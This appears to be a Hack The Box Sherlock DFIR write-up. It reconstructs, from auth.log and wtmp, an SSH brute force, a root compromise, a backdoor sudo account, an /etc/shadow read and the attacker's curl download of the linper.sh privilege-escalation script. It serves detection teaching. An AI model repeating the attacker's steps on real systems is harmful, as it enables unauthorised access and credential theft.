---
aliases: ["/writeups/sherlock-brutus/"]
title: "HTB Sherlock — Brutus (DFIR)"
date: 2026-12-03
side: "blue"
summary: "Linux auth.log and wtmp analysis reconstructs an SSH brute-force attack that compromised root in under a second, then watches the attacker create a persistent backdoor account and download a privesc enumeration script."
tags: ["dfir", "htb-sherlock", "linux-forensics", "auth-log", "wtmp", "persistence"]
---
A Linux host-forensics Sherlock: two log sources, `auth.log` and `wtmp`, are enough to build a full timeline of an SSH brute-force, the resulting root compromise, and the backdoor account the attacker leaves behind.

## Evidence

- `auth.log` — text log of authentication events: SSH, `sudo`/`su`, cron, `useradd`/`usermod`, etc. (`/var/log/auth.log` on Debian/Ubuntu, `/var/log/secure` on RHEL/CentOS).
- `wtmp` — binary login/logout history, parsed with `utmpdump` (`apt install util-linux`). Its sibling files are `/var/run/utmp` (currently logged-in users) and `/var/log/btmp` (failed logins).

## Investigation

**Scoping the incident.** `auth.log` is only 385 lines — short enough to scan directly. The whole file spans a 21-minute window, **06:18:01 to 06:41:01**. A quick service breakdown confirms SSH and cron dominate:

```bash
cat auth.log | cut -d' ' -f 6 | cut -d[ -f1 | sort | uniq -c | sort -nr
```

**The brute force.** `grep sshd` on the log shows failed logins against five different usernames running from **06:31:33 to 06:31:42** — nine seconds, far too fast for a human typing at a keyboard. A histogram of attempted usernames:

```bash
cat auth.log | grep Failed | cut -d: -f4 | cut -d' ' -f5- | rev | cut -d' ' -f6- | rev | sort | uniq -c | sort -nr
```

Five usernames tried, two of them valid. The source IP for all of it: **`65.2.161.68`**.

**The successful login.** Grepping for `Accepted` finds a successful root login immediately followed by a disconnect in the same second — consistent with a brute-force tool (Hydra or NetExec) validating a hit and moving on, logging the success for the attacker to use manually later. The account that got popped: **root**.

**The real session.** A second, separate root authentication at **06:32:44** is the actual interactive login. `wtmp` shows the terminal session opening one second later, at 06:32:45 — the one-second gap is normal: `auth.log` fires when SSH *starts* authenticating, `wtmp` logs when the *terminal session* actually opens after the password is verified against `/etc/shadow`.

**Building persistence.** Walking the rest of `auth.log` chronologically:

| Time (UTC) | Event |
| --- | --- |
| 06:18:01 | First entry in `auth.log` |
| 06:31:33 | SSH brute force starts |
| 06:31:40 | root SSH login succeeds (brute-force validation hit) |
| 06:31:42 | SSH brute force stops |
| 06:32:44 | Interactive SSH login as root |
| 06:32:45 | Terminal session opens as root (`wtmp`) |
| 06:34:18 | `cyberjunkie` user + group created |
| 06:35:15 | `cyberjunkie` added to the `sudo` group |
| 06:37:24 | root session disconnects |
| 06:37:34 | SSH login as `cyberjunkie` |
| 06:37:35 | Terminal session opens as `cyberjunkie` |
| 06:37:57 | `cyberjunkie` reads `/etc/shadow` via `sudo` |
| 06:39:38 | `cyberjunkie` downloads `linper.sh` |
| 06:41:01 | Last entry in `auth.log` |

The backdoor account creation maps directly to MITRE ATT&CK **T1136.001 — Create Account: Local Account**. The root session lasted 279 seconds (06:32:45 → 06:37:24) before the attacker logged back in as their new low-and-slow account.

**Post-compromise activity.** As `cyberjunkie`, the attacker dumps `/etc/shadow` for offline hash cracking, then pulls down a privilege-escalation enumeration script:

```
curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

No further activity appears in the logs after that.

## Core techniques

| Technique | Purpose |
| --- | --- |
| `auth.log` timeline reconstruction | Separate brute-force noise from the real login |
| `wtmp` / `utmpdump` | Confirm interactive session start times independent of `auth.log` |
| `cut`/`grep`/`sort uniq -c` pipelines | Extract service and username histograms from unstructured text logs |
| MITRE ATT&CK mapping | Translate `useradd`/`usermod` activity into a named technique |

## Defensive lessons

- Nine failed logins in nine seconds across five usernames is a textbook brute-force signature — rate-based SSH auth alerting (fail2ban or equivalent, plus SIEM correlation) would have caught this well before the successful hit.
- A new local account followed within minutes by addition to `sudo` is a high-confidence persistence indicator; alert on `useradd`/`usermod -aG sudo` pairs close together in time, especially right after a root login from a brute-forced session.
- `/etc/shadow` reads via `sudo cat` are rarely legitimate outside of specific admin workflows — worth its own detection rule.
